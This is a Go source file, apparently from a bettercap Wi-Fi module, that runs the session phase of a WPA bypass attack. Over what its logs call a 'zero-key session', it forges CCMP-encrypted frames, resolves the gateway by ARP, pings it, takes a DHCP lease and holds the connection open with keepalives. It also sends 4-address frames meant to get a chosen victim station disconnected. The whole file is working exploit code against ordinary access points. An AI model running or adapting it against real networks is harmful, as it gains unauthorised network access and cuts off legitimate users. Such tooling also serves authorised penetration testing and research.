//go:build linux

package wifi

import (
	"bytes"
	"crypto/rand"
	"encoding/binary"
	"errors"
	"fmt"
	"net"
	"time"

	"github.com/bettercap/bettercap/v2/modules/wifi/wpa"
)

func ipString(ip []byte) string {
	if len(ip) != 4 {
		return "?"
	}
	return fmt.Sprintf("%d.%d.%d.%d", ip[0], ip[1], ip[2], ip[3])
}

type saenguineSession struct {
	b          *saenguineBypass
	plan       *saenguineProbePlan
	entry      *saenguineProbeEntry
	tracker    *saenguineTracker
	tk         []byte
	pn         uint64
	gatewayMAC []byte
}

func (b *saenguineBypass) newSession(entry *saenguineProbeEntry, tracker *saenguineTracker, plan *saenguineProbePlan) *saenguineSession {
	return &saenguineSession{
		b:          b,
		plan:       plan,
		entry:      entry,
		tracker:    tracker,
		tk:         append([]byte(nil), entry.tk...),
		pn:         entry.pn,
		gatewayMAC: append([]byte(nil), tracker.hitGatewayMAC...),
	}
}

func (s *saenguineSession) nextPN() uint64 {
	s.pn++
	return s.pn
}

func (s *saenguineSession) sendPlain(plain, dstMAC []byte) error {
	header := wpa.BuildProtectedDataHeader(s.b.bssid, s.b.sta, dstMAC, s.b.nextSeq())
	frame, err := wpa.CCMPEncrypt(s.tk, header, plain, s.nextPN(), 0)
	if err != nil {
		return err
	}
	return s.b.link.send(frame)
}

func (s *saenguineSession) resolveARP(senderIP, targetIP []byte, timeout time.Duration) ([]byte, bool) {
	for attempt := 0; attempt < 2; attempt++ {
		plain := append(append([]byte{}, saenguineLLCARP...), wpa.ARPPayload(s.b.sta, senderIP, targetIP)...)
		header := wpa.BuildProtectedDataHeader(s.b.bssid, s.b.sta, saenguineBcast, s.b.nextSeq())
		frame, err := wpa.CCMPEncrypt(s.tk, header, plain, s.nextPN(), 0)
		sent := time.Now()
		if err != nil {
			continue
		}
		if err := s.b.link.send(frame); err != nil {
			continue
		}
		var sha []byte
		_, ok := s.b.link.waitFor(timeout, func(rx saenguineRx) bool {
			if rx.at.Before(sent) || len(rx.frame) < 24 || !bytes.Equal(rx.frame[4:10], s.b.sta) || !bytes.Equal(rx.frame[10:16], s.b.bssid) || !wpa.IsProtectedDataFrame(rx.frame) {
				return false
			}
			dec := wpa.CCMPDecrypt(s.tk, rx.frame)
			if !wpa.ValidARPReply(dec, senderIP, targetIP) {
				return false
			}
			arp, ok := wpa.ParseARP(dec)
			if ok && arp != nil {
				sha = append([]byte(nil), arp.SHA...)
			}
			return true
		})
		if ok && len(sha) == 6 {
			return sha, true
		}
	}
	return nil, false
}

func (s *saenguineSession) pingAP(senderIP, targetIP, gatewayMAC []byte, count int, timeout time.Duration) int {
	var seed [2]byte
	_, _ = rand.Read(seed[:])
	ident := binary.BigEndian.Uint16(seed[:])
	replies := 0
	for n := 1; n <= count; n++ {
		plain := append(append([]byte{}, saenguineLLCIP...), wpa.BuildICMPPacket(senderIP, targetIP, ident, uint16(n), []byte(wpa.MTKPingPayload), false)...)
		header := wpa.BuildProtectedDataHeader(s.b.bssid, s.b.sta, gatewayMAC, s.b.nextSeq())
		frame, err := wpa.CCMPEncrypt(s.tk, header, plain, s.nextPN(), 0)
		sent := time.Now()
		if err != nil {
			s.b.logf("ping %d/%d: could not encrypt frame: %v", n, count, err)
			continue
		}
		if err := s.b.link.send(frame); err != nil {
			s.b.logf("ping %d/%d: could not send frame: %v", n, count, err)
			continue
		}
		_, ok := s.b.link.waitFor(timeout, func(rx saenguineRx) bool {
			if rx.at.Before(sent) || len(rx.frame) < 24 {
				return false
			}
			if !bytes.Equal(rx.frame[4:10], s.b.sta) || !bytes.Equal(rx.frame[10:16], s.b.bssid) || !wpa.IsProtectedDataFrame(rx.frame) {
				return false
			}
			plain := wpa.CCMPDecrypt(s.tk, rx.frame)
			return wpa.ValidPingReply(plain, senderIP, targetIP, ident, uint16(n))
		})
		if ok {
			replies++
			s.b.logf("ping %d/%d: encrypted echo reply from %s (%s) in %.1f ms",
				n, count, ipString(targetIP), net.HardwareAddr(gatewayMAC), time.Since(sent).Seconds()*1000)
		} else {
			s.b.logf("ping %d/%d: no verified echo reply within %.1f s", n, count, timeout.Seconds())
		}
	}
	return replies
}

func (s *saenguineSession) sendDHCP(msgType byte, requestedIP, serverID []byte, xid uint32, identOffset uint16, hostname []byte) error {
	payload := wpa.BuildDHCPPacket(s.b.sta, xid, msgType, requestedIP, serverID, hostname)
	ip := wpa.BuildIPv4UDPPacket([]byte{0, 0, 0, 0}, []byte{255, 255, 255, 255}, 68, 67, payload, uint16(xid)+identOffset)
	plain := append(append([]byte{}, saenguineLLCIP...), ip...)
	return s.sendPlain(plain, saenguineBcast)
}

func (s *saenguineSession) waitDHCP(xid uint32, types ...byte) (*wpa.MTKDHCP, bool) {
	want := make(map[byte]bool, len(types))
	for _, t := range types {
		want[t] = true
	}
	var found *wpa.MTKDHCP
	_, ok := s.b.link.waitFor(s.b.opts.dhcpTimeout, func(rx saenguineRx) bool {
		if len(rx.frame) < 24 || !bytes.Equal(rx.frame[4:10], s.b.sta) || !bytes.Equal(rx.frame[10:16], s.b.bssid) || !wpa.IsProtectedDataFrame(rx.frame) {
			return false
		}
		plain := wpa.CCMPDecrypt(s.tk, rx.frame)
		dhcp, ok := wpa.ParseDHCP(plain)
		if !ok || dhcp.XID != xid || !want[dhcp.Type] || !bytes.Equal(dhcp.Chaddr, s.b.sta) {
			return false
		}
		found = dhcp
		return true
	})
	if !ok {
		return nil, false
	}
	return found, true
}

func cloneBytes(b []byte) []byte {
	if b == nil {
		return nil
	}
	return append([]byte(nil), b...)
}

func mergeDHCP(base, update *wpa.MTKDHCP) *wpa.MTKDHCP {
	out := &wpa.MTKDHCP{
		XID:      base.XID,
		Type:     base.Type,
		Yiaddr:   cloneBytes(base.Yiaddr),
		Chaddr:   cloneBytes(base.Chaddr),
		SrcIP:    cloneBytes(base.SrcIP),
		Server:   cloneBytes(base.Server),
		Lease:    base.Lease,
		HasLease: base.HasLease,
		Subnet:   cloneBytes(base.Subnet),
		Router:   cloneBytes(base.Router),
		DNS:      base.DNS,
	}
	if update != nil {
		if anyNonZero(update.Yiaddr) {
			out.Yiaddr = cloneBytes(update.Yiaddr)
		}
		if len(update.Server) >= 4 && anyNonZero(update.Server) {
			out.Server = cloneBytes(update.Server)
		}
		if update.HasLease {
			out.Lease = update.Lease
			out.HasLease = true
		}
		if len(update.Subnet) >= 4 && anyNonZero(update.Subnet) {
			out.Subnet = cloneBytes(update.Subnet)
		}
		if len(update.Router) >= 4 && anyNonZero(update.Router) {
			out.Router = cloneBytes(update.Router)
		}
		if len(update.DNS) > 0 {
			out.DNS = update.DNS
		}
		if len(update.SrcIP) >= 4 && anyNonZero(update.SrcIP) {
			out.SrcIP = cloneBytes(update.SrcIP)
		}
		if len(update.Chaddr) == 6 {
			out.Chaddr = cloneBytes(update.Chaddr)
		}
		out.Type = update.Type
	}
	if !anyNonZero(out.Yiaddr) && anyNonZero(base.Yiaddr) {
		out.Yiaddr = cloneBytes(base.Yiaddr)
	}
	return out
}

func (s *saenguineSession) describeLease(lease *wpa.MTKDHCP) string {
	parts := []string{fmt.Sprintf("leased %s", ipString(lease.Yiaddr))}
	if len(lease.Server) >= 4 && anyNonZero(lease.Server) {
		parts = append(parts, "from "+ipString(lease.Server))
	}
	if lease.HasLease {
		parts = append(parts, fmt.Sprintf("for %d s", lease.Lease))
	}
	if len(lease.Subnet) >= 4 && anyNonZero(lease.Subnet) {
		parts = append(parts, "mask "+ipString(lease.Subnet))
	}
	if len(lease.Router) >= 4 && anyNonZero(lease.Router) {
		parts = append(parts, "router "+ipString(lease.Router))
	}
	if len(lease.DNS) > 0 {
		names := make([]string, 0, len(lease.DNS))
		for _, dns := range lease.DNS {
			names = append(names, ipString(dns))
		}
		parts = append(parts, "DNS "+fmt.Sprintf("%v", names))
	}
	return "DHCP: " + joinStrings(parts, ", ")
}

func joinStrings(parts []string, sep string) string {
	out := ""
	for i, p := range parts {
		if i > 0 {
			out += sep
		}
		out += p
	}
	return out
}

func (s *saenguineSession) dhcpLeaseFull(xid uint32, hostname []byte) (*wpa.MTKDHCP, error) {
	opts := s.b.opts
	s.b.logf("DHCP: discover xid %08x, unicast reply requested", xid)
	var offer *wpa.MTKDHCP
	for attempt := 0; attempt < opts.dhcpRetries; attempt++ {
		if err := s.sendDHCP(1, nil, nil, xid, uint16(attempt), hostname); err != nil {
			return nil, err
		}
		if candidate, ok := s.waitDHCP(xid, 2); ok && anyNonZero(candidate.Yiaddr) {
			offer = candidate
			break
		}
	}
	if offer == nil {
		return nil, errors.New("no DHCP offer")
	}
	server := offer.Server
	if len(server) < 4 || !anyNonZero(server) {
		server = offer.SrcIP
	}
	s.b.logf("DHCP: offer %s from %s", ipString(offer.Yiaddr), ipString(server))

	var answer *wpa.MTKDHCP
	for attempt := 0; attempt < opts.dhcpRetries; attempt++ {
		if err := s.sendDHCP(3, offer.Yiaddr, server, xid, uint16(attempt), hostname); err != nil {
			return nil, err
		}
		if candidate, ok := s.waitDHCP(xid, 5, 6); ok {
			answer = candidate
			break
		}
	}
	if answer == nil {
		return nil, fmt.Errorf("no DHCP ACK from %s", ipString(server))
	}
	if answer.Type == 6 {
		return nil, fmt.Errorf("DHCP server %s refused the requested address", ipString(server))
	}
	return mergeDHCP(offer, answer), nil
}

func (s *saenguineSession) dhcpCompleteOffer(offer *wpa.MTKDHCP, hostname []byte) (*wpa.MTKDHCP, error) {
	opts := s.b.opts
	server := offer.Server
	if len(server) < 4 || !anyNonZero(server) {
		server = offer.SrcIP
	}
	s.b.logf("DHCP: requesting offered %s from %s", ipString(offer.Yiaddr), ipString(server))
	var answer *wpa.MTKDHCP
	for attempt := 0; attempt < opts.dhcpRetries; attempt++ {
		if err := s.sendDHCP(3, offer.Yiaddr, server, offer.XID, uint16(attempt), hostname); err != nil {
			return nil, err
		}
		if candidate, ok := s.waitDHCP(offer.XID, 5, 6); ok {
			answer = candidate
			break
		}
	}
	if answer == nil {
		return nil, fmt.Errorf("no DHCP ACK from %s", ipString(server))
	}
	if answer.Type == 6 {
		return nil, fmt.Errorf("DHCP server %s refused the requested address", ipString(server))
	}
	return mergeDHCP(offer, answer), nil
}

func (s *saenguineSession) fourAddressTest(victim []byte, count int, gap time.Duration) (kicked, promoted int) {
	watch := func(d time.Duration) {
		deadline := time.Now().Add(d)
		for {
			left := time.Until(deadline)
			if left <= 0 {
				return
			}
			rx, ok := s.b.link.recv(left)
			if !ok {
				return
			}
			f := rx.frame
			if len(f) < 26 || !bytes.Equal(f[10:16], s.b.bssid) {
				continue
			}
			if bytes.Equal(f[4:10], victim) {
				if _, ok := wpa.ParseReasonCode(f); ok {
					kicked++
					if kicked <= 3 {
						s.b.logf("4-ADDRESS: access point -> victim: disconnection frame seen")
					}
				}
			}
			if bytes.Equal(f[4:10], s.b.sta) && len(f) >= 24 && f[0]&0x0c == 0x08 && f[1]&0x03 == 0x03 {
				promoted++
				if promoted == 1 {
					s.b.logf("4-ADDRESS: access point now sends 4-address frames to this station")
				}
			}
		}
	}
	for i := 0; i < count; i++ {
		s.pn++
		frame, err := wpa.BuildFourAddressProtected(s.b.bssid, s.b.sta, victim, s.b.nextSeq(), s.tk, s.pn)
		if err != nil {
			s.b.logf("4-ADDRESS: could not build frame: %v", err)
			continue
		}
		if err := s.b.link.send(frame); err != nil {
			s.b.logf("4-ADDRESS: could not send frame: %v", err)
			continue
		}
		s.b.logf("4-ADDRESS: frame %d/%d sent (Address 2 = this station, Address 4 = victim %s)", i+1, count, net.HardwareAddr(victim))
		watch(gap)
	}
	watch(6 * time.Second)
	return kicked, promoted
}

func (s *saenguineSession) holdSession(lease *wpa.MTKDHCP, gatewayIP, gatewayMAC []byte, seconds time.Duration) {
	leasedIP := lease.Yiaddr
	var seed [2]byte
	_, _ = rand.Read(seed[:])
	ident := binary.BigEndian.Uint16(seed[:])
	icmpSeq := uint16(0)
	deadline := time.Now().Add(seconds)
	nextTx := time.Now()
	sent, answered := 0, 0
	s.b.logf("HOLD: keeping %s online as %s via %s", ipString(leasedIP), ipString(gatewayIP), net.HardwareAddr(gatewayMAC))
	for {
		now := time.Now()
		if !now.Before(deadline) {
			break
		}
		if !now.Before(nextTx) {
			arpPlain := append(append([]byte{}, saenguineLLCARP...), wpa.ARPPayload(s.b.sta, leasedIP, gatewayIP)...)
			_ = s.sendPlain(arpPlain, gatewayMAC)
			icmpSeq++
			icmpPlain := append(append([]byte{}, saenguineLLCIP...), wpa.BuildICMPPacket(leasedIP, gatewayIP, ident, icmpSeq, []byte(wpa.MTKPingPayload), false)...)
			_ = s.sendPlain(icmpPlain, gatewayMAC)
			sent += 2
			nextTx = now.Add(s.b.opts.holdInterval)
		}
		wait := time.Until(nextTx)
		if left := time.Until(deadline); left < wait {
			wait = left
		}
		if wait > 200*time.Millisecond {
			wait = 200 * time.Millisecond
		}
		if wait <= 0 {
			continue
		}
		waitDeadline := time.Now().Add(wait)
		for {
			left := time.Until(waitDeadline)
			if left <= 0 {
				break
			}
			select {
			case <-s.b.ctx.Done():
				s.b.logf("HOLD: interrupted")
				return
			default:
			}
			rx, ok := s.b.link.recv(left)
			if !ok {
				break
			}
			if len(rx.frame) < 24 || !bytes.Equal(rx.frame[4:10], s.b.sta) || !bytes.Equal(rx.frame[10:16], s.b.bssid) || !wpa.IsProtectedDataFrame(rx.frame) {
				continue
			}
			plain := wpa.CCMPDecrypt(s.tk, rx.frame)
			if plain == nil {
				continue
			}
			if arp, ok := wpa.ParseARP(plain); ok && arp.Op == 1 && bytes.Equal(arp.TPA, leasedIP) {
				reply := append(append([]byte{}, saenguineLLCARP...), wpa.ARPReplyPayload(s.b.sta, leasedIP, arp.SHA, arp.SPA)...)
				_ = s.sendPlain(reply, arp.SHA)
				answered++
				continue
			}
			if icmp, ok := wpa.ParseICMP(plain); ok && icmp.Type == 8 && bytes.Equal(icmp.DstIP, leasedIP) && len(rx.frame) >= 22 {
				reply := append(append([]byte{}, saenguineLLCIP...), wpa.BuildICMPPacket(leasedIP, icmp.SrcIP, icmp.Ident, icmp.Seq, icmp.Payload, true)...)
				_ = s.sendPlain(reply, rx.frame[16:22])
				answered++
			}
		}
	}
	s.b.logf("HOLD: finished; %d keepalive frames sent, %d router probes answered", sent, answered)
}

func (s *saenguineSession) run() error {
	opts := s.b.opts
	tracker := s.tracker
	senderIP := tracker.hitSenderIP
	targetIP := tracker.hitTargetIP
	gatewayMAC := tracker.hitGatewayMAC
	var lease *wpa.MTKDHCP

	if s.plan.kind == probeKindARP {
		if opts.ping && len(senderIP) == 4 && len(targetIP) == 4 && len(gatewayMAC) == 6 {
			replies := s.pingAP(senderIP, targetIP, gatewayMAC, 3, 500*time.Millisecond)
			s.b.logf("PING: %d of 3 encrypted ICMP echo requests to %s answered over the zero-key session", replies, ipString(targetIP))
		}
		if opts.dhcp {
			var seed [4]byte
			_, _ = rand.Read(seed[:])
			xid := binary.BigEndian.Uint32(seed[:])
			got, err := s.dhcpLeaseFull(xid, []byte(opts.dhcpHostname))
			if err != nil {
				s.b.logf("DHCP: no lease obtained (%v)", err)
			} else {
				lease = got
				s.b.logf("%s", s.describeLease(lease))
			}
		}
	} else {
		offer := tracker.hitOffer
		if opts.dhcp && offer != nil {
			got, err := s.dhcpCompleteOffer(offer, []byte(opts.dhcpHostname))
			if err != nil {
				s.b.logf("DHCP: no lease obtained (%v)", err)
			} else {
				lease = got
				s.b.logf("%s", s.describeLease(lease))
			}
		}
		if lease != nil {
			gw := lease.Router
			if len(gw) < 4 || !anyNonZero(gw) {
				gw = lease.Server
			}
			if len(gw) < 4 || !anyNonZero(gw) {
				gw = targetIP
			}
			if len(gw) == 4 && anyNonZero(gw) {
				if sha, ok := s.resolveARP(lease.Yiaddr, gw, 500*time.Millisecond); ok {
					gatewayMAC = sha
					s.b.logf("ARP: resolved gateway %s at %s", ipString(gw), net.HardwareAddr(sha))
				}
			}
		}
		if opts.ping {
			if lease != nil {
				gw := lease.Router
				if len(gw) < 4 || !anyNonZero(gw) {
					gw = lease.Server
				}
				if len(gw) < 4 || !anyNonZero(gw) {
					gw = targetIP
				}
				if len(gw) == 4 && len(gatewayMAC) == 6 {
					replies := s.pingAP(lease.Yiaddr, gw, gatewayMAC, 3, 500*time.Millisecond)
					s.b.logf("PING: %d of 3 encrypted ICMP echo requests to %s answered over the zero-key session", replies, ipString(gw))
				}
			} else if offer != nil && len(senderIP) == 4 && len(targetIP) == 4 && len(gatewayMAC) == 6 {
				replies := s.pingAP(senderIP, targetIP, gatewayMAC, 3, 500*time.Millisecond)
				s.b.logf("PING: %d of 3 encrypted ICMP echo requests to %s answered over the zero-key session", replies, ipString(targetIP))
			}
		}
	}

	if len(opts.victim) == 6 {
		kicked, promoted := s.fourAddressTest(opts.victim, opts.fourAddressCount, opts.fourAddressGap)
		status := "no disconnection towards the victim seen"
		if kicked > 0 {
			status = fmt.Sprintf("%d disconnection frame(s) from the access point to the victim seen", kicked)
		}
		promotedText := "no 4-address frame from the access point to this station seen"
		if promoted > 0 {
			promotedText = "the access point answered this station in 4-address format"
		}
		s.b.logf("4-ADDRESS: %d frame(s) sent from the zero-key session with Address 4 = %s; %s; %s",
			opts.fourAddressCount, net.HardwareAddr(opts.victim), status, promotedText)
	}

	if opts.hold > 0 {
		if lease == nil {
			s.b.logf("HOLD: no lease, so the session cannot be kept online")
		} else {
			gw := lease.Router
			if len(gw) < 4 || !anyNonZero(gw) {
				gw = lease.Server
			}
			if len(gw) < 4 || !anyNonZero(gw) {
				gw = targetIP
			}
			s.holdSession(lease, gw, gatewayMAC, time.Duration(opts.hold)*time.Second)
		}
	}
	return nil
}
